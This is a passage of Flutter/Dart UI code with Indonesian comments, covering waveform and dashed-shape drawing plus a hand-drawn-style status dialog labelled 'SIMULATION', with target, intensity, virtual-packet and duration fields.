        final prevY = waveBaseY - waveHistory[i - 1] * waveMaxH;
        final midX = (prevX + x) / 2;
        path.quadraticCurveTo(prevX, prevY, midX, (prevY + y) / 2);
      }
    }
    path.lineTo(w, waveBaseY - waveHistory.last * waveMaxH);

    final wavePaint = Paint()
      ..style = PaintingStyle.stroke
      ..color = inkMain.withOpacity(isOffline ? 0.45 : 0.92)
      ..strokeWidth = isKilling ? 2.3 : 1.9
      ..strokeCap = StrokeCap.round;
    canvas.drawPath(path, wavePaint);

    final fill = Path.from(path);
    fill.lineTo(w, h);
    fill.lineTo(0, h);
    fill.close();
    final fillPaint = Paint()
      ..color = inkMain.withOpacity(isOffline ? 0.04 : isKilling ? 0.14 : 0.09);
    canvas.drawPath(fill, fillPaint);

    // 7. Tanda siku gambar teknik di pojok atas kanvas
    const tick = 9.0;
    const pad = 12.0;
    final corner = Paint()
      ..color = const Color(0xFF1E1B2E).withOpacity(0.35)
      ..strokeWidth = 1.5;
    canvas.drawLine(Offset(pad, pad + tick), Offset(pad, pad), corner);
    canvas.drawLine(Offset(pad, pad), Offset(pad + tick, pad), corner);
    canvas.drawLine(Offset(w - pad - tick, pad), Offset(w - pad, pad), corner);
    canvas.drawLine(Offset(w - pad, pad), Offset(w - pad, pad + tick), corner);
  }

  void _drawDashedLine(
    Canvas canvas,
    Offset a,
    Offset b,
    Paint paint, [
    double dashLen = 5,
    double gap = 5,
  ]) {
    final total = (b - a).distance;
    if (total <= 0) return;
    final dir = (b - a) / total;
    double pos = 0;
    bool on = true;
    while (pos < total) {
      final seg = min(dashLen, total - pos);
      if (on) {
        canvas.drawLine(a + dir * pos, a + dir * (pos + seg), paint);
      }
      pos += on ? dashLen : gap;
      on = !on;
    }
  }

  void _drawDashedCircle(Canvas canvas, Offset c, double r, Paint paint) {
    final circumference = 2 * pi * r;
    final n = max(8, (circumference / 10).floor());
    for (int i = 0; i < n; i += 2) {
      final a0 = (i / n) * 2 * pi;
      final a1 = ((i + 1) / n) * 2 * pi;
      canvas.drawArc(
        Rect.fromCircle(center: c, radius: r),
        a0,
        a1 - a0,
        false,
        paint,
      );
    }
  }
}

// Dialog status — padanan StatusDialog.tsx di index.html (termasuk kotak meta 2 kolom)
class _StatusDialog extends StatelessWidget {
  final String title;
  final String message;
  final bool isError;
  final bool isStop;
  final List<_DialogMetaItem>? meta;
  final VoidCallback onClose;

  const _StatusDialog({
    required this.title,
    required this.message,
    required this.isError,
    required this.isStop,
    this.meta,
    required this.onClose,
  });

  @override
  Widget build(BuildContext context) {
    const ink = Color(0xFF1E1B2E);
    final accentBar = isError
        ? const Color(0xFFDC2626)
        : isStop
            ? const Color(0xFFFBBF24)
            : const Color(0xFF6D28D9);
    final iconBg = isError
        ? const Color(0xFFFEE2E2)
        : isStop
            ? const Color(0xFFFEF3C7)
            : const Color(0xFFEDE9FE);
    final iconColor = isError
        ? const Color(0xFFB91C1C)
        : isStop
            ? const Color(0xFF92400E)
            : const Color(0xFF6D28D9);
    final btnBg = isError
        ? const Color(0xFFDC2626)
        : isStop
            ? ink
            : const Color(0xFF6D28D9);
    final badge = isError ? "ERROR" : isStop ? "SELESAI" : "AKTIF";
    final dialogIcon = isError
        ? Icons.warning_amber_rounded
        : isStop
            ? Icons.stop
            : Icons.check_circle_outline;

    return Dialog(
      backgroundColor: Colors.transparent,
      elevation: 0,
      child: Container(
        constraints: const BoxConstraints(maxWidth: 400),
        decoration: BoxDecoration(
          color: const Color(0xFFFDFBF7),
          borderRadius: const BorderRadius.only(
            topLeft: Radius.circular(255),
            topRight: Radius.circular(15),
            bottomRight: Radius.circular(225),
            bottomLeft: Radius.circular(15),
          ),
          border: Border.all(color: ink, width: 2.5),
          boxShadow: const [
            BoxShadow(color: ink, offset: Offset(5, 6), blurRadius: 0),
          ],
        ),
        child: ClipRRect(
          borderRadius: const BorderRadius.only(
            topLeft: Radius.circular(255),
            topRight: Radius.circular(15),
            bottomRight: Radius.circular(225),
            bottomLeft: Radius.circular(15),
          ),
          child: Stack(
            children: [
              // Accent bar atas dengan garis bawah tinta
              Positioned(
                top: 0,
                left: 0,
                right: 0,
                height: 7,
                child: Container(
                  decoration: BoxDecoration(
                    color: accentBar,
                    border: const Border(
                      bottom: BorderSide(color: ink, width: 1),
                    ),
                  ),
                ),
              ),
              Padding(
                padding: const EdgeInsets.fromLTRB(24, 24, 24, 24),
                child: Column(
                  mainAxisSize: MainAxisSize.min,
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    const SizedBox(height: 4),
                    Padding(
                      padding: const EdgeInsets.only(right: 24),
                      child: Row(
                        crossAxisAlignment: CrossAxisAlignment.start,
                        children: [
                          Container(
                            height: 48,
                            width: 48,
                            decoration: BoxDecoration(
                              color: iconBg,
                              borderRadius: const BorderRadius.only(
                                topLeft: Radius.circular(46),
                                topRight: Radius.circular(54),
                                bottomRight: Radius.circular(50),
                                bottomLeft: Radius.circular(50),
                              ),
                              border: Border.all(color: ink, width: 2),
                              boxShadow: const [
                                BoxShadow(
                                  color: ink,
                                  offset: Offset(2, 2),
                                  blurRadius: 0,
                                ),
                              ],
                            ),
                            child: Icon(dialogIcon, size: 22, color: iconColor),
                          ),
                          const SizedBox(width: 16),
                          Expanded(
                            child: Column(
                              crossAxisAlignment: CrossAxisAlignment.start,
                              children: [
                                Text(
                                  "$badge · SIMULATION",
                                  style: const TextStyle(
                                    fontFamily: 'CourierPrime',
                                    package: 'google_fonts',
                                    fontSize: 10.5,
                                    fontWeight: FontWeight.bold,
                                    color: Color(0xFF6E6880),
                                    letterSpacing: 1.6,
                                  ),
                                ),
                                const SizedBox(height: 2),
                                Text(
                                  title,
                                  style: const TextStyle(
                                    fontFamily: 'ArchitectsDaughter',
                                    package: 'google_fonts',
                                    fontSize: 20,
                                    fontWeight: FontWeight.bold,
                                    color: ink,
                                  ),
                                ),
                              ],
                            ),
                          ),
                        ],
                      ),
                    ),
                    const SizedBox(height: 16),
                    Text(
                      message,
                      style: const TextStyle(
                        fontFamily: 'PatrickHand',
                        package: 'google_fonts',
                        fontSize: 15,
                        color: ink,
                        height: 1.5,
                      ),
                    ),
                    // Kotak metadata 2 kolom (Target & Intensitas / Paket Virtual & Durasi)
                    if (meta != null && meta!.isNotEmpty) ...[
                      const SizedBox(height: 16),
                      _DashedRRectBox(
                        borderColor: ink.withOpacity(0.25),
                        strokeWidth: 2,
                        radius: 12,
                        backgroundColor: Colors.white,
                        padding: const EdgeInsets.all(12),
                        child: Row(
                          children: meta!.map((item) {
                            return Expanded(
                              child: Column(
                                crossAxisAlignment: CrossAxisAlignment.start,
                                children: [
                                  Text(
                                    item.label.toUpperCase(),
                                    style: const TextStyle(
                                      fontFamily: 'CourierPrime',
                                      package: 'google_fonts',
                                      fontSize: 10,
                                      fontWeight: FontWeight.bold,
                                      color: Color(0xFF6E6880),
                                      letterSpacing: 0.8,
                                    ),
                                  ),
                                  const SizedBox(height: 2),
                                  Text(
                                    item.value,
                                    overflow: TextOverflow.ellipsis,
                                    style: const TextStyle(
                                      fontFamily: 'CourierPrime',
                                      package: 'google_fonts',
                                      fontSize: 12,
                                      fontWeight: FontWeight.bold,
                                      color: ink,
                                    ),
                                  ),
                                ],
                              ),
                            );
                          }).toList(),
                        ),
                      ),
                    ],
                    const SizedBox(height: 24),
                    Align(
                      alignment: Alignment.centerRight,
                      child: _SketchButton(
                        size: const Size(124, 44),
                        radius: const BorderRadius.only(
                          topLeft: Radius.circular(18),
                          topRight: Radius.circular(240),
                          bottomRight: Radius.circular(14),
                          bottomLeft: Radius.circular(210),
                        ),
                        bg: btnBg,
                        onTap: onClose,
                        child: const Text(
                          "Mengerti",
                          style: TextStyle(
                            fontFamily: 'ArchitectsDaughter',
                            package: 'google_fonts',
                            fontSize: 15,
                            fontWeight: FontWeight.bold,
                            color: Colors.white,
                            letterSpacing: 0.5,
                          ),
                        ),
                      ),
                    ),
                  ],
                ),
              ),
              Positioned(
                top: 14,
                right: 14,
                child: GestureDetector(
                  onTap: onClose,
                  child: const SizedBox(
                    height: 32,
                    width: 32,
                    child: Center(
                      child: Icon(
                        Icons.close,
                        size: 16,
                        color: Color(0xFF4B465C),
                      ),
                    ),
                  ),
                ),
              ),
            ],
          ),
        ),
      ),
    );
  }
}